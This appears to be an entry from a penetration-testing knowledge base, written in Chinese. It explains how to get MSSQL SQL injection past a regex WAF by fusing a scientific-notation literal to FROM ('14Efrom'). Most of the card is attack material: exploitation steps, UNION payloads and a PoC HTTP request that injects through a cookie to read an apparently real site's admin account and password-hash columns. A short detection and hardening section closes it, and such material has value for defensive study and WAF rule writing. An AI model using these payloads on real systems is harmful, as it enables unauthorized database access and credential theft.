---
id: web-generic-sqli-mssql-scientific-notation-efrom-waf-bypass
title: MSSQL 注入绕过 select…from 正则 WAF：用科学计数法把 E 粘在 from 前（14Efrom）
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-scientific-notation-efrom-waf-bypass
aliases:
- Efrom 绕过
- 14Efrom
- 科学计数法绕 WAF
- select from 正则绕过
- MSSQL 数字字面量粘连 from
- SQL 注入 WAF 绕过 科学计数
tags:
- sqli
- mssql
- waf-bypass
- scientific-notation
- union
- error-based
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T02:06:45+08:00'
  notes: 已对照原文与图20-25核对：WAF 拦截 select…from 空白/注释分隔（图20/22），本地 SQL Server 验证 select * from admin where id=-1 union select 1,2,3Efrom admin 返回 1/2/3（图23），目标 cookie user_id 用 14Efrom Sysadmin 后回显管理员列 Admin（图25），与卡内原理/步骤/PoC一致；未复跑目标环境，WAF 具体规则仅按原文 fuzz 结论描述。
---

## 一句话结论

当 WAF 用「`select` + 空白/注释 + … + 空白/注释 + `from`」的正则拦截联合注入时，利用 T-SQL 允许科学计数法数字字面量以 `E` 结尾的语法，把 payload 写成 `union select 1,2,3Efrom admin`：WAF 看到的 `3Efrom` 是一个连续词，不匹配 `from` 前的空白规则；SQL Server 则把 `3E` 解析为浮点字面量、`from` 解析为关键字，查询正常执行并发回数据。

## 原理

- 典型 WAF 规则匹配 `select` 与 `from` 之间的空白/注释/数字组合，例如 `select\s+...\s+from`、`select.+?\/\*.*?\*\/from` 等；只要 `from` 前是空白、注释结束符 `*/`、右括号等“分隔类”字符，就判定为注入。
- SQL Server 的数字字面量支持科学计数法，`3E`/`14E` 这类以 `E` 结尾的写法可被解析为浮点常量（等价于 `3E0`/`14E0`）；而词法分析在 `E` 后遇到 `f` 时结束数字 token，`from` 作为独立关键字继续解析。
- 于是 `3Efrom` 在 SQL 语义上是「数字 3E + from」，在 WAF 正则里是一个不含空白的单词；规则的 `from` 前分隔符条件不成立，请求放行。
- 该技巧要求注入点位于可选择列的位置（UNION 或 SELECT 列表），把数字字面量放在原 `from` 前最后一个位置；如果是 `where` 后注入，也可改写条件结尾让 `from` 粘连。
- 与 `%0a` 插关键字、注释拆分不同，科学计数法不依赖空白被解析，也不依赖注释符能用；它是通过改变 SQL 词法边界让关键字与数字合并成一个合法 token。

## 触发条件

- 后端为 Microsoft SQL Server（T-SQL 科学计数法 + `E` 结尾字面量成立）。
- WAF 的规则基于「`from` 前必须有空白/注释」的正则，且未对 `Efrom` 这种粘连写法做词法级检测。
- 存在 UNION/数字型注入点，能控制 SELECT 列表或表达式位置。
- 目标表/列名已知（源码审计或 information_schema/sys 查询）。

## 利用步骤

1. 先用 `union select 1,2,3 from admin` 触发 WAF，确认拦截规则针对 `select…from` 的空白位置。
2. 在本地 SQL Server 验证 `select 1,2,3Efrom admin` 能执行并返回三列（或目标上直接试）。
3. 把目标列替换为要读的字段：`union select top 1 1,2,3,SysAdmin1,5,6,7,8,9,10,11,12,13,14Efrom Sysadmin--++`。
4. 逐步取 `SysAdmin2` 等密码列；若列数不符，按报错/回显调整数字占位。
5. 遇到 `select` 侧同样被拦时，可配合大小写、注释或双写；核心是让 `from` 与一个以 `E` 结尾的数字紧贴。

## PoC

```http
GET /xxx_info.aspx?card_id=80990703 HTTP/1.1
Host: target
Cookie: user_id=-42681 union select top 1 1,2,3,SysAdmin1,5,6,7,8,9,10,11,12,13,14Efrom Sysadmin--++;
```

```sql
-- SQL Server 本地验证
select * from admin where id=-1 union select 1,2,3Efrom admin
-- 返回三列：1 / 2 / 3
```

```text
# 目标响应中原「就诊卡号」位置回显 SysAdmin1（管理员账号），
# 把列换成 SysAdmin2 可读密码哈希
```

## 变体与关联

- 变体：`123Efrom`、`1.5Efrom`、`0Efrom` 等不同数字前缀，按目标列类型与 WAF 规则尝试；`E` 与 `from` 之间不能插空白。
- 变体：若 `select` 与数字之间也被严格拦截，可把 `select` 双写/大小写，或改用 `union all select`。
- 关联：[[web-generic-sqli-waf-newline-keyword-split-hex]] 是空白/关键字拆分思路；[[web-generic-sqli-keyword-double-write-bypass]] 是关键字替换为空的双写；[[web-generic-sqli-stacked-query-statement-chaining]] 是另一类多语句绕过。本卡是词法层让 `from` 失去分隔符的绕过。
- 边界：MySQL/PostgreSQL 不支持该数字字面量写法；WAF 升级为词法分析或直接匹配 `Efrom`/`[0-9]Efrom` 时失效；非 MSSQL 目标链断。

## 检测与防御

- 检测：请求参数出现 `[0-9]Efrom`、`[0-9]E(\s*)from` 紧贴写法，或 `union select` 列表末尾为数字+E；SQL 错误/慢查询日志出现同类 token。
- 修复：WAF 使用数据库词法解析而非纯正则，识别数字字面量与关键字边界；升级规则拦截 `Efrom`。
- 加固：参数化查询从根源消除注入；对注入点做类型强转（int）；数据库最小权限与错误回显关闭。
